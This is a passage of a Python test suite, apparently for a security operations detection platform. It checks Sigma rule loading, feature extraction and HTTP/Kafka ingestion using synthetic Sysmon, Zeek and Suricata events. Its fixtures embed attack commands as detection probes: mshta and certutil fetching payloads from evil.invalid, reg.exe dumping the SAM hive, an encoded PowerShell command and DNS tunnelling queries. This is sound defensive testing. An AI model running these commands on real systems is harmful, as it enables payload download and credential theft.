    extractor = DeterministicFeatureExtractor()
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    multi_source_events = [
        _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=")),
        _normalize("zeek", _zeek_json("dns", {"uid": "F42_DNS", "id.orig_h": "10.0.1.10", "id.resp_h": "8.8.8.8", "id.resp_p": 53, "query": "84f1c9a2e4b8d103.c2.tunnel", "qtype_name": "NULL"})),
        _normalize("suricata", _suricata_json({"event_type": "alert", "flow_id": 4299, "src_ip": "198.51.100.77", "dest_ip": "10.0.1.10", "dest_port": 4444, "proto": "TCP", "alert": {"severity": 1, "action": "allowed", "signature": "ET MALWARE Beacon", "category": "A Network Trojan was Detected"}})),
        _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "Administrator", "LogonType": "10", "IpAddress": "203.0.113.20"})),
        _normalize("auth", _auth_syslog("Failed password for invalid user oracle from 198.51.100.80 port 51200 ssh2")),
    ]

    async def _verify_parity() -> None:
        for ev in multi_source_events:
            snap = copy.deepcopy(ev)
            f1 = extractor.extract_features(ev)
            f2 = extractor.extract_features(ev)
            assert ev == snap
            assert f1 == f2
            assert set(f1.keys()) == {"categorical", "network", "process", "file", "dns", "temporal"}
            assert "behavioral" not in f1
            assert "time_since_last_event_from_host" not in f1["temporal"]
            assert f1["file"]["hash_known_malware"] is None
            assert isinstance(f1["categorical"]["severity"], int)
            assert isinstance(f1["temporal"]["is_business_hours"], bool)

            sync_out = engine.evaluate_event_outcome(ev, features=f1)
            async_out = await engine.evaluate_event_outcome_async(ev, features=f1)
            proto_list = await engine.evaluate(ev, f1)
            assert len(sync_out.results) == len(async_out.results) == len(proto_list)
            for s, a, p in zip(sync_out.results, async_out.results, proto_list):
                assert s.detector_id == a.detector_id == p["detector_id"]
                assert s.rule_metadata == a.rule_metadata == p["rule_metadata"]
                assert s.explanation_data == a.explanation_data == p["explanation_data"]
                assert s.feature_snapshot == a.feature_snapshot

    asyncio.run(_verify_parity())

    # Reject malformed/non-UTC/ineligible inputs explicitly without fabricating values
    with pytest.raises(FeatureExtractionError):
        extractor.extract_features({"event_id": "x", "source": "sysmon", "event_category": "process", "event_type": "process.create", "host": "h1", "severity": 1, "timestamp": "2026-12-05T10:00:00"})
    with pytest.raises(FeatureExtractionError):
        extractor.extract_features({"event_id": "x", "source": "unknown_src", "event_category": "process", "event_type": "process.create", "host": "h1", "severity": 1, "timestamp": "2026-12-05T10:00:00Z"})

    # Retained unsupported dependencies fail explicitly / remain unmapped
    with pytest.raises(SigmaUnsupportedRuleError):
        parse_sigma_rule_yaml("title: Zeek Notice Unmapped\nlogsource:\n  product: zeek\n  service: notice\ndetection:\n  sel:\n    action: 'a'\n  condition: sel\n")
    with pytest.raises(SigmaUnsupportedRuleError):
        parse_sigma_rule_yaml("title: Linux SU Unmapped\nlogsource:\n  product: linux\n  service: su\ndetection:\n  sel:\n    action: 'su_success'\n  condition: sel\n")
    for unmapped in ("conn_state", "history", "orig_bytes", "resp_bytes", "note", "msg", "StartAddress", "StartModule", "StartFunction"):
        assert unmapped not in AUTOSOC_SIGMA_FIELD_MAP


def test_day42_http_and_kafka_pipeline_disabled_and_optin_e2e_and_week7_contract_readiness() -> None:
    """
    Isolated full-pipeline E2E verification across HTTP and Kafka ingestion paths plus
    Week 7 AlertGenerator interface-readiness assessment (zero schema modifications).
    """
    # 1. Confirm default disabled state before & outside scoped override
    assert Settings(_env_file=None).SIGMA_DETECTION_ENABLED is False
    assert resolve_safe_runtime_detection_hook(Settings(_env_file=None)) is None
    assert inspect.signature(IngestionService.ingest_envelope).parameters["detection_hook"].default is None
    assert inspect.signature(KafkaIngestionBridge.__init__).parameters["detection_hook"].default is None
    assert kafka_ingestion_bridge._detection_hook is None

    # 2. HTTP ingestion disabled by default -> 0 DetectionResult rows created
    mem_disabled = InMemoryDetectionResultsSession()
    app_disabled = create_app()

    async def _db_disabled():
        yield mem_disabled

    app_disabled.dependency_overrides[get_db] = _db_disabled
    now_utc = datetime.now(timezone.utc)
    recent_iso = (now_utc - timedelta(seconds=10)).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    ingest_iso = now_utc.strftime("%Y-%m-%dT%H:%M:%S.000Z")
    ps_xml = _sysmon_process_create_xml(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA= --token=Day42SecretToken",
    ).replace("2026-12-05T15:34:00.000Z", recent_iso)
    ps_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": "day42-sensor-http",
        "ingest_time": ingest_iso,
        "raw_hash": compute_raw_hash(ps_xml),
        "raw_payload": ps_xml,
    }
    try:
        with TestClient(app_disabled) as c_dis:
            st_dis = c_dis.get("/api/v1/detections/rules/sigma/status")
            assert st_dis.status_code == 200 and st_dis.json()["runtime_enabled"] is False
            r_dis = c_dis.post("/api/v1/events/ingest", json=ps_env)
            assert r_dis.status_code == 201
            assert mem_disabled.detection_result_rows == []
    finally:
        app_disabled.dependency_overrides.clear()

    # 3. Scoped temporary opt-in runtime test (restored immediately afterwards)
    mem_optin = InMemoryDetectionResultsSession()
    optin_cfg = SigmaConfig(enabled=True, fail_on_invalid_rules=True)
    optin_hook = resolve_safe_runtime_detection_hook(config=optin_cfg)
    assert isinstance(optin_hook, DetectionResultPipelineService)

    app_optin = create_app()

    async def _db_optin():
        yield mem_optin

    from app.api.v1.endpoints.events import get_detection_hook

    app_optin.dependency_overrides[get_db] = _db_optin
    app_optin.dependency_overrides[get_detection_hook] = lambda: optin_hook

    ps_opt_xml = _sysmon_process_create_xml(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        f"powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA= --token=Day42SecretToken --nonce={uuid4().hex[:8]}",
    ).replace("2026-12-05T15:34:00.000Z", recent_iso)
    ps_opt_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": "day42-sensor-http-optin",
        "ingest_time": ingest_iso,
        "raw_hash": compute_raw_hash(ps_opt_xml),
        "raw_payload": ps_opt_xml,
    }

    zeek_raw = _zeek_json(
        "dns",
        {
            "ts": now_utc.timestamp() - 10.0,
            "uid": f"D42K1-{uuid4().hex[:8]}",
            "query": "84f1c9a2e4b8d103.c2.tunnel",
            "qtype_name": "NULL",
        },
    )
    zeek_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "zeek",
        "sensor_id": "day42-sensor-kafka",
        "ingest_time": ingest_iso,
        "raw_hash": compute_raw_hash(zeek_raw),
        "raw_payload": zeek_raw,
    }

    async def _run_kafka_and_failopen() -> None:
        producer = RecordingKafkaProducer()
        consumer = FakeKafkaConsumer()
        norm_svc = NormalizationService()
        bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: producer),
            ingestion_service=IngestionService(dedup_cache=None),
            normalization_service=norm_svc,
            detection_hook=optin_hook,
            session_factory=lambda: _Ctx(mem_optin),
        )
        kafka_contract = RawKafkaMessageContract(
            topic=KafkaTopic.RAW_ZEEK,
            partition_key=build_kafka_message_key(
                sensor_id=zeek_env["sensor_id"],
                source_type="zeek",
                raw_hash=zeek_env["raw_hash"],
                ingestion_id=zeek_env["ingestion_id"],
            ),
            envelope=IngestionEnvelope(**zeek_env),
            correlation=KafkaCorrelationMetadata(
                correlation_id="corr-day42-kafka",
                ingestion_id=zeek_env["ingestion_id"],
                source_type="zeek",
                sensor_id=zeek_env["sensor_id"],
                raw_hash=zeek_env["raw_hash"],
                ingest_time=zeek_env["ingest_time"],
                pipeline_stage="ingestion",
            ),
        )
        assert kafka_contract.topic == KafkaTopic.RAW_ZEEK
        msg = FakeKafkaMessage(
            topic=KafkaTopic.RAW_ZEEK.value,
            value=kafka_contract.envelope.model_dump_json().encode("utf-8"),
        )
        res = await bridge.process_message(msg, consumer=consumer)
        assert res.outcome == "persisted" and res.committed is True

        # Fault isolation check: failing detection hook must NOT break HTTP/Kafka event ingestion
        class _BrokenHook:
            async def process_normalized_event(self, session: Any, norm_row: Any) -> Dict[str, Any]:
                raise RuntimeError("Simulated Day 42 detection failure")

        broken_bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: producer),
            ingestion_service=IngestionService(dedup_cache=None),
            normalization_service=norm_svc,
            detection_hook=_BrokenHook(),
            session_factory=lambda: _Ctx(mem_optin),
        )
        fail_env = dict(zeek_env, ingestion_id=str(uuid4()), sensor_id="day42-failopen-kafka")
        fail_msg = FakeKafkaMessage(
            topic=KafkaTopic.RAW_ZEEK.value,
            value=json.dumps(fail_env).encode("utf-8"),
        )
        fail_res = await broken_bridge.process_message(fail_msg, consumer=consumer)
        assert fail_res.outcome == "persisted" and fail_res.committed is True

    class _Ctx:
        def __init__(self, sess: InMemoryDetectionResultsSession) -> None:
            self._s = sess

        async def __aenter__(self) -> InMemoryDetectionResultsSession:
            return self._s

        async def __aexit__(self, *_a: Any) -> bool:
            return False

    try:
        with TestClient(app_optin) as c_opt:
            r_http = c_opt.post("/api/v1/events/ingest", json=ps_opt_env)
            assert r_http.status_code == 201
            # Duplicate ingestion_id must be rejected cleanly with HTTP 409
            r_dup = c_opt.post("/api/v1/events/ingest", json=ps_opt_env)
            assert r_dup.status_code == 409

        asyncio.run(_run_kafka_and_failopen())

        # Verify expected detections persisted across both HTTP (1001) and Kafka (5001)
        assert any(r.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001" for r in mem_optin.detection_result_rows)
        assert any(r.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001" for r in mem_optin.detection_result_rows)

        # Verify secret redaction & Week 7 dedup key computability from persisted DetectionResultRecord
        dedup_window_seconds = 300
        for rec in mem_optin.detection_result_rows:
            validate_detection_result_record_payloads(rec)
            assert "Day42SecretToken" not in json.dumps(rec.evidence)
            dto = to_detection_result_dto(rec)
            assert dto.detector_id and isinstance(dto.detector_id, str)
            assert dto.source_event_ref.host and isinstance(dto.source_event_ref.host, str)
            ts_str = rec.event_timestamp or dto.source_event_ref.timestamp
            ts_epoch = datetime.fromisoformat(ts_str.replace("Z", "+00:00")).timestamp()
            bucket = math.floor(ts_epoch / dedup_window_seconds)
            dedup_hash = hashlib.sha256(
                f"{dto.detector_id}{dto.source_event_ref.host}{bucket}".encode("utf-8")
            ).hexdigest()
            assert len(dedup_hash) == 64
            norm_match = next(
                n for n in mem_optin.normalized_rows if n.event_id == rec.source_event_id
            )
            cand = sigma_result_to_detection_candidate(dto, norm_match, rule_metadata=rec.rule_metadata)
            assert cand.rule_id == dto.detector_id
    finally:
        app_optin.dependency_overrides.clear()

    # Confirm disabled-by-default remains intact after scoped test override
    assert Settings(_env_file=None).SIGMA_DETECTION_ENABLED is False


# ===========================================================================
# PART B — DJ Week 6 Architecture, PostgreSQL & Concurrency Closeout Tests
# ===========================================================================

_LIVE_SENSOR_PREFIX = "day42-dj-live-"
_MIGRATIONS_DIR = REPO_ROOT / "backend" / "app" / "db" / "migrations"


def _recent_utc_iso(offset_seconds: int = 0) -> str:
    dt = datetime.now(timezone.utc) - timedelta(minutes=2) + timedelta(seconds=offset_seconds)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _make_mshta_dual_envelope(
    sensor_tag: str,
    *,
    pid: int = 4201,
    ingestion_id: Optional[str] = None,
    extra_cmd: str = "",
) -> Dict[str, Any]:
    ev_ts = _recent_utc_iso(0)
    in_ts = _recent_utc_iso(1)
    cmd = f"mshta.exe http://evil.invalid/day42_{pid}.hta {extra_cmd}".strip()
    raw_xml = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
        f"<EventRecordID>{pid}</EventRecordID><TimeCreated SystemTime='{ev_ts}'/>"
        f"<Computer>wkst-day42-{pid}.corp.local</Computer></System><EventData>"
        "<Data Name='User'>CORP\\alice</Data>"
        "<Data Name='Image'>C:\\Windows\\System32\\mshta.exe</Data>"
        f"<Data Name='CommandLine'>{cmd}</Data>"
        "<Data Name='ParentImage'>C:\\Program Files\\Microsoft Office\\Office16\\WINWORD.EXE</Data>"
        f"<Data Name='ProcessId'>{pid}</Data>"
        "<Data Name='ParentProcessId'>1040</Data>"
        "</EventData></Event>"
    )
    return {
        "ingestion_id": ingestion_id or str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": sensor_tag,
        "ingest_time": in_ts,
        "raw_hash": compute_raw_hash(raw_xml),
        "raw_payload": raw_xml,
    }


def _make_zeek_dns_c2_envelope(sensor_tag: str, seq: int = 1) -> Dict[str, Any]:
    ev_ts = datetime.now(timezone.utc) - timedelta(minutes=2)
    in_ts = _recent_utc_iso(1)
    payload = json.dumps(
        {
            "ts": round(ev_ts.timestamp(), 3),
            "uid": f"ZDNS42_{seq}",
            "log_type": "dns",
            "id.orig_h": f"10.0.42.{(seq % 200) + 1}",
            "id.resp_h": "198.51.100.53",
            "id.resp_p": 53,
            "proto": "udp",
            "query": f"k9q8w7e6r5t4y3u2i1o0p9a8s7d6f5g4.{seq}.tunnel.invalid",
            "qtype_name": "NULL",
        }
    )
    return {
        "ingestion_id": str(uuid4()),
        "source_type": "zeek",
        "sensor_id": sensor_tag,
        "ingest_time": in_ts,
        "raw_hash": compute_raw_hash(payload),
        "raw_payload": payload,
    }


def _make_benign_suricata_envelope(sensor_tag: str, seq: int = 1) -> Dict[str, Any]:
    ev_ts = _recent_utc_iso(0)
    in_ts = _recent_utc_iso(1)
    payload = json.dumps(
        {
            "timestamp": ev_ts,
            "event_type": "alert",
            "host": f"sur-day42-{seq}.corp.local",
            "src_ip": f"10.0.42.{(seq % 200) + 1}",
            "dest_ip": "93.184.216.34",
            "alert": {"severity": 1, "action": "allowed", "signature": f"ET INFO Query {seq}", "category": "Misc activity"},
        }
    )
    return {
        "ingestion_id": str(uuid4()),
        "source_type": "suricata",
        "sensor_id": sensor_tag,
        "ingest_time": in_ts,
        "raw_hash": compute_raw_hash(payload),
        "raw_payload": payload,
    }


async def _ensure_pg_ready_or_skip() -> str:
    pg_uri = settings.async_database_uri
    if not pg_uri.startswith("postgresql+asyncpg://"):
        pytest.skip(f"PostgreSQL backend not active: {pg_uri}")
    try:
        global_db_engine.sync_engine.dispose(close=False)
        try:
            await asyncio.wait_for(_init_db_schema(), timeout=15.0)
        finally:
            await close_db()
            await global_db_engine.dispose()
    except Exception as exc:
        pytest.skip(f"Live PostgreSQL unavailable for Day 42 verification: {exc}")
    return pg_uri


async def _cleanup_day42_pg(pg_fac: async_sessionmaker[AsyncSession]) -> None:
    async with pg_fac() as s:
        subq_norm = select(NormalizedEvent.event_id).where(
            NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
        )
        subq_raw = select(RawEventEnvelope.ingestion_id).where(
            RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
        )
        await s.execute(
            delete(DetectionResultRecord).where(
                DetectionResultRecord.source_event_id.in_(subq_norm)
            )
        )
        await s.execute(
            delete(EventEnrichment).where(EventEnrichment.ingestion_id.in_(subq_raw))
        )
        await s.execute(
            delete(NormalizedEvent).where(
                NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
        )
        await s.execute(
            delete(RawEventEnvelope).where(
                RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
        )
        await s.commit()


def _make_pg_app(pg_fac: async_sessionmaker[AsyncSession]) -> Any:
    app = create_app()

    async def _override_db():
        async with pg_fac() as s:
            yield s

    app.dependency_overrides[get_db] = _override_db
    return app


# ---------------------------------------------------------------------------
# 1. Six-Namespace Deterministic Feature Extraction Verification
# ---------------------------------------------------------------------------


def test_day42_feature_extraction_six_namespaces_contracts_and_boundaries() -> None:
    """
    Verify all 6 canonical EventFeatures namespaces across supported sources,
    deterministic output, boundaries, malformed/unsupported rejection,
    non-fabrication guarantees, ORM/JSONB compatibility, and sync/async parity.
    """
    extractor = DeterministicFeatureExtractor()
    normalizer = DeterministicEventNormalizer()

    expected_ns = {
        "categorical": set(CategoricalFeatures.model_fields.keys()),
        "network": set(NetworkFeatures.model_fields.keys()),
        "process": set(ProcessFeatures.model_fields.keys()),
        "file": set(FileFeatures.model_fields.keys()),
        "dns": set(DnsFeatures.model_fields.keys()),
        "temporal": set(TemporalFeatures.model_fields.keys()),
    }
    assert set(EventFeatures.model_fields.keys()) == set(expected_ns.keys())
    assert "behavioral" not in EventFeatures.model_fields
    assert "time_since_last_event_from_host" not in TemporalFeatures.model_fields

    # Normalize representative events from all 5 supported parser sources
    raw_samples = [
        (
            "sysmon",
            _sysmon_process_create_xml(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=",
                parent_image=r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
            ),
        ),
        (
            "zeek",
            _zeek_json(
                "dns",
                {
                    "uid": "DAY42-DNS",
                    "id.orig_h": "198.51.100.44",
                    "id.resp_h": "10.0.4.10",
                    "id.resp_p": 4444,
                    "proto": "udp",
                    "query": "a1b2c3d4.sub1.evil.example.",
                    "qtype_name": "TXT",
                },
            ),
        ),
        (
            "suricata",
            _suricata_json(
                {
                    "event_type": "alert",
                    "src_ip": "198.51.100.77",
                    "dest_ip": "10.0.2.20",
                    "dest_port": 443,
                    "proto": "TCP",
                    "alert": {"severity": 2, "signature": "Test Suricata Alert", "category": "Attempted Admin"},
                    "fileinfo": {"filename": "/tmp/dropper.ps1"},
                }
            ),
        ),
        (
            "windows_event_log",
            _winsec_xml(4625, {"TargetUserName": "alice", "IpAddress": "203.0.113.90", "LogonType": "3"}),
        ),
        (
            "auth",
            _auth_syslog("Failed password for root from 203.0.113.10 port 2222 ssh2"),
        ),
    ]

    for src_type, payload in raw_samples:
        norm_res = normalizer.normalize_envelope(
            {
                "ingestion_id": str(uuid4()),
                "source_type": src_type,
                "sensor_id": f"{_LIVE_SENSOR_PREFIX}feat-{src_type}",
                "ingest_time": _recent_utc_iso(),
                "raw_hash": compute_raw_hash(payload),
                "raw_payload": payload,
            }
        )
        assert norm_res.event is not None
        snap_before = copy.deepcopy(norm_res.model_dump())

        # Extract from NormalizationResult, NormalizedSecurityEvent dict, and ORM NormalizedEvent
        feats_from_res = extractor.extract_features(norm_res)
        feats_from_ev = extractor.extract_features(norm_res.event.model_dump())
        orm_row = NormalizedEvent(
            id=10,
            event_id=norm_res.event.event_id,
            raw_envelope_id=10,
            ingestion_id=norm_res.event.ingestion_id,
            event_timestamp=norm_res.event.timestamp,
            source_type=src_type,
            sensor_id=f"{_LIVE_SENSOR_PREFIX}feat-{src_type}",
            event_category=norm_res.event.event_category.value,
            event_type=norm_res.event.event_type,
            host=norm_res.event.host,
            user_name=norm_res.event.user,
            source_ip=norm_res.event.source_ip,
            destination_ip=norm_res.event.destination_ip,
            source_port=norm_res.event.source_port,
            destination_port=norm_res.event.destination_port,
            protocol=norm_res.event.protocol.value if norm_res.event.protocol else None,
            process=norm_res.event.process,
            file_hash=norm_res.event.file_hash,
            domain=norm_res.event.domain,
            command_line=norm_res.event.command_line,
            severity=norm_res.event.severity,
            event_metadata=copy.deepcopy(norm_res.event.metadata),
            normalization_status=norm_res.normalization_status.value,
        )
        feats_from_orm = extractor.extract_features(orm_row)
        assert feats_from_res == feats_from_ev == feats_from_orm
        assert norm_res.model_dump() == snap_before  # non-mutating
        assert json.loads(json.dumps(feats_from_res)) == feats_from_res

        validated = EventFeatures(**feats_from_res)
        for ns_name, field_set in expected_ns.items():
            assert set(feats_from_res[ns_name].keys()) == field_set
        assert validated.categorical.source == src_type

    # Boundary & missing/null/malformed checks
    base_norm = {
        "event_id": str(uuid4()),
        "ingestion_id": str(uuid4()),
        "timestamp": "2026-12-07T08:59:59.000Z",  # Monday 08:59:59 UTC -> non-business hour
        "source": "zeek",
        "event_category": "network",
        "event_type": "network.dns",
        "host": "wks-boundary-01",
        "severity": 1,
        "source_ip": "not-an-ip",
        "destination_ip": "10.1.2.3",
        "destination_port": 1023,
        "process": "-",
        "file_hash": "unknown",
        "domain": "LOCALHOST.",
        "command_line": "hello\x00bad",
        "metadata": {
            "source_fields": {"conn_state": "SF", "orig_bytes": 999, "TargetFilename": "/x/.hidden"},
            "unmapped_custom_key": "must_not_create_feature",
        },
    }
    b_early = extractor.extract_event_features(base_norm)
    assert b_early.categorical.severity == 1
    assert b_early.categorical.is_internal_src is None
    assert b_early.categorical.is_internal_dst is True
    assert b_early.network.dst_port_well_known is True
    assert b_early.network.dst_port_suspicious is False
    assert b_early.network.is_external_to_internal is None
    assert b_early.process.process_name is None
    assert b_early.process.command_line_length is None  # control char safely nulled
    assert b_early.file.has_hash is None
    assert b_early.file.file_extension is None  # dotfile has no extension
    assert b_early.dns.domain_length == len("localhost")
    assert b_early.dns.tld is None
    assert b_early.temporal.day_of_week == 0
    assert b_early.temporal.hour_of_day == 8
    assert b_early.temporal.is_business_hours is False

    # Boundary shifts: 09:00 UTC business hour + suspicious port 4444 + ext .ps1 + file context
    in_hours = dict(
        base_norm,
        timestamp="2026-12-07T09:00:00.000Z",
        event_category="file",
        event_type="file.create",
        source="sysmon",
        source_ip="203.0.113.5",
        destination_port=4444,
        severity=5,
        process=r"C:\Temp\certutil.exe",
        command_line="certutil.exe -decode a.txt b.exe",
        domain="sub.a.example.org.",
        metadata={"parent_process": "WINWORD.EXE", "source_fields": {"TargetFilename": r"C:\Temp\a.PS1"}},
    )
    b_in = extractor.extract_event_features(in_hours)
    assert b_in.temporal.is_business_hours is True
    assert b_in.network.is_external_to_internal is True
    assert b_in.network.dst_port_well_known is False
    assert b_in.network.dst_port_suspicious is True
    assert b_in.process.is_lolbin is True
    assert b_in.process.parent_child_suspicious is True
    assert b_in.process.has_encoded_command is False
    b_enc = extractor.extract_event_features(
        dict(in_hours, command_line="powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=")
    )
    assert b_enc.process.has_encoded_command is True
    assert b_in.file.has_hash is False  # file context without hash
    assert b_in.file.file_extension == ".ps1"
    assert b_in.dns.tld == "org"
    assert b_in.dns.subdomain_count == 2
    assert isinstance(b_in.dns.domain_entropy, float) and b_in.dns.domain_entropy > 0

    # End of business hours (17:00 UTC) and port bounds (0, 65535 vs invalid 65536/bool)
    b_close = extractor.extract_event_features(
        dict(base_norm, timestamp="2026-12-07T17:00:00.000Z", destination_port=65536)
    )
    assert b_close.temporal.is_business_hours is False
    assert b_close.network.dst_port_well_known is None
    assert b_close.network.dst_port_suspicious is None

    # Unsupported sources / ineligible statuses / invalid severities raise cleanly
    for bad_ev in (
        dict(base_norm, source="auditd"),
        dict(base_norm, disposition="rejected"),
        dict(base_norm, normalization_status="failed"),
        dict(base_norm, severity=0),
        dict(base_norm, severity=True),
        dict(base_norm, timestamp="2026-12-07T09:00:00"),  # naive timestamp
    ):
        with pytest.raises(FeatureExtractionError):
            extractor.extract_features(bad_ev)

    # Verify Sigma engine sync/async parity consumes exact extracted features
    report = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
    pos_norm = _normalize_sample(
        "sysmon",
        _sysmon_process_create_xml(
            r"C:\Windows\System32\mshta.exe",
            "mshta.exe http://evil.invalid/day42.hta",
            parent_image=r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
        ),
    )
    sync_out = engine.evaluate_event_outcome(pos_norm)
    async_out = asyncio.run(engine.evaluate_event_outcome_async(pos_norm))
    batch_sync = engine.evaluate_batch([pos_norm])
    batch_async = asyncio.run(engine.evaluate_batch_async([pos_norm]))
    assert [r.detector_id for r in sync_out.results] == [r.detector_id for r in async_out.results]
    assert [r.detector_id for r in batch_sync.results] == [r.detector_id for r in batch_async.results]
    assert sync_out.results and sync_out.results[0].feature_snapshot == async_out.results[0].feature_snapshot


# ---------------------------------------------------------------------------
# 2. Integrated 40-Rule Sigma Catalog, Limits, Evaluation & API Parity
# ---------------------------------------------------------------------------


def test_day42_sigma_40_rule_catalog_limits_mappings_and_api_parity(
    tmp_path: Path,
) -> None:
    """
    Verify 40 loaded Sigma rules, unique UUIDs, strict zero-issue load,
    deterministic rule hashes, size/count limit enforcement, unsupported field
    non-fabrication, full 40-rule evaluation coverage, and catalog API parity.
    """
    report_a = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    report_b = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    assert report_a.loaded_count == 40
    assert report_a.issue_count == 0
    assert report_b.loaded_count == 40 and report_b.issue_count == 0

    ids_a = [r.metadata.rule_id for r in report_a.rules]
    assert len(ids_a) == 40
    assert len(set(ids_a)) == 40
    for rid in ids_a:
        assert UUID(rid).version in (4, None) or str(UUID(rid)) == rid.lower()

    hashes_a = {r.metadata.rule_id: r.metadata.rule_hash for r in report_a.rules}
    hashes_b = {r.metadata.rule_id: r.metadata.rule_hash for r in report_b.rules}
    assert hashes_a == hashes_b
    assert all(
        isinstance(h, str) and h.startswith("sha256:") and len(h) == 71
        for h in hashes_a.values()
    )

    # Disabled strict config remains inert; enabled strict config loads all 40 valid rules
    strict_disabled_cfg = SigmaConfig(enabled=False, fail_on_invalid_rules=True)
    strict_disabled_bundle = create_sigma_engine_bundle(config=strict_disabled_cfg)
    assert strict_disabled_bundle.enabled is False
    assert strict_disabled_bundle.engine is None
    assert strict_disabled_bundle.pipeline_service is None
    assert strict_disabled_bundle.loaded_rule_count == 0

    strict_enabled_cfg = SigmaConfig(enabled=True, fail_on_invalid_rules=True)
    strict_enabled_bundle = create_sigma_engine_bundle(config=strict_enabled_cfg)
    assert strict_enabled_bundle.enabled is True
    assert strict_enabled_bundle.loaded_rule_count == 40
    assert strict_enabled_bundle.issue_count == 0

    # Enforce rule-count & rule-byte bounds plus duplicate rule_id rejection
    with pytest.raises(SigmaConfigurationError):
        SigmaConfig(enabled=False, max_rules=0)
    with pytest.raises(SigmaConfigurationError):
        SigmaConfig(enabled=False, max_rules=MAX_SIGMA_MAX_RULES + 1)

    bounded_report = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR, max_rules=DEFAULT_SIGMA_MAX_RULES - 60  # max_rules=4 < 40
    )
    assert bounded_report.loaded_count == 4
    assert any(i.error_type == "rule_limit_exceeded" for i in bounded_report.issues)

    # Duplicate rule ID + oversized file rejection in an isolated tmp directory
    sample_rule_text = (DEFAULT_RULES_DIR / "win_powershell_encoded_command.yml").read_text(encoding="utf-8")
    (tmp_path / "r1.yml").write_text(sample_rule_text, encoding="utf-8")
    (tmp_path / "r2_dup.yml").write_text(sample_rule_text, encoding="utf-8")
    (tmp_path / "r3_huge.yml").write_text(
        sample_rule_text + "\n# " + ("x" * (DEFAULT_SIGMA_MAX_RULE_BYTES + 100)),
        encoding="utf-8",
    )
    tmp_report = load_sigma_rules_from_directory(
        tmp_path, trusted_root=tmp_path, max_rule_bytes=MAX_SIGMA_YAML_BYTES
    )
    assert tmp_report.loaded_count == 1
    assert any("Duplicate Sigma rule_id" in i.message for i in tmp_report.issues)
    assert any("exceeds maximum" in i.message.lower() or "size" in i.message.lower() for i in tmp_report.issues)

    # Verify unsupported Zeek/Linux/Sysmon logsources & unmapped fields fail or stay unmapped
    for bad_yaml in (
        "title: Bad Zeek Notice\nlogsource:\n  product: zeek\n  service: notice\ndetection:\n  sel:\n    note: Scan\n  condition: sel\n",
        "title: Bad Linux Su\nlogsource:\n  product: linux\n  service: su\ndetection:\n  sel:\n    user: root\n  condition: sel\n",
        "title: Bad Sysmon Corr\nlogsource:\n  product: windows\n  service: sysmon\ndetection:\n  sel:\n    EventID: 1\n  condition: sel | count() by host > 3\n",
    ):
        with pytest.raises(SigmaUnsupportedRuleError):
            parse_sigma_rule_yaml(bad_yaml)
    for forbidden_field in ("conn_state", "orig_bytes", "duration", "StartAddress", "note"):
        assert forbidden_field not in AUTOSOC_SIGMA_FIELD_MAP

    # Verify all 40 rules execute and match their respective normalized telemetry families
    engine, engine_report = SigmaDetectionEngine.from_directory()
    assert engine_report.loaded_count == 40
    probes: List[Tuple[str, Dict[str, Any]]] = [
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA="))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\certutil.exe", "certutil.exe -urlcache -split -f http://evil.invalid/a.exe"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", parent_image=r"C:\Program Files\Microsoft Office\WINWORD.EXE"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004", _normalize_sample("zeek", _zeek_json("dns", {"uid": "D42-1004", "query": "a9f8c7b6d5e4f3a291827364.sub1.tunnel.example", "qtype_name": "A"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1005", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\reg.exe", r"reg.exe save hklm\sam C:\Temp\sam.hiv"))),
